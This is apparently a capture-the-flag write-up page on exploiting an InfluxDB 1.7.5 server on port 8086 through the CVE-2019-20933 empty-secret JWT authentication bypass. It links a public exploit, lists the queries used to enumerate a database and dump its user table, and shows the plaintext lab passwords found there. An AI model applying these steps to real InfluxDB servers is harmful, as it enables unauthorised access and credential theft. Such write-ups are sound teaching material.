---
icon: globe
description: InfluxDB CVE-2019-20933 authentication bypass, database enumeration, and credential discovery.
layout:
  description:
    visible: false
---

# InfluxDB - 8086

Port 8086 exposes InfluxDB version 1.7.5. The target is affected by an InfluxDB authentication bypass issue:

<figure><img src="../.gitbook/assets/{317A43DB-B062-4926-AC09-41A23065BA7F}.png" alt=""><figcaption></figcaption></figure>

**Vulnerability:**[CVE-2019-20933](https://nvd.nist.gov/vuln/detail/CVE-2019-20933)

{% embed url="https://github.com/LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933" %}

{% hint style="info" %}
This vulnerability allows authentication bypass by exploiting a JWT token whose `SharedSecret` is empty, which grants access to the database.
{% endhint %}

<figure><img src="../.gitbook/assets/{6EE18961-54B1-4819-A38C-D1338A4D6626}.png" alt=""><figcaption></figcaption></figure>

#### Access to the Database

Once connected to InfluxDB, list the available databases:

```sql
SHOW DATABASES;
```

Select the `devzat` database and explore user data. Start by listing the measurements (tables):

```sql
SHOW MEASUREMENTS;
```

The **`user`** table contains useful information. To explore the columns of this measurement, run:

```sql
SHOW FIELD KEYS FROM "user";
```

Display the first 10 results from the `user` table:

```sql
SELECT * FROM "user" LIMIT 10;
```

<table data-header-hidden><thead><tr><th width="357"></th><th></th></tr></thead><tbody><tr><td><strong>password</strong></td><td><strong>username</strong></td></tr><tr><td>WillyWonka2021</td><td>wilhelm</td></tr><tr><td>woBeeYareedahc7Oogeephies7Aiseci</td><td>catherine</td></tr><tr><td>RoyalQueenBee$</td><td>charles</td></tr></tbody></table>

The password for _catherine_ is **`woBeeYareedahc7Oogeephies7Aiseci`**, which allows access to the user **flag**.
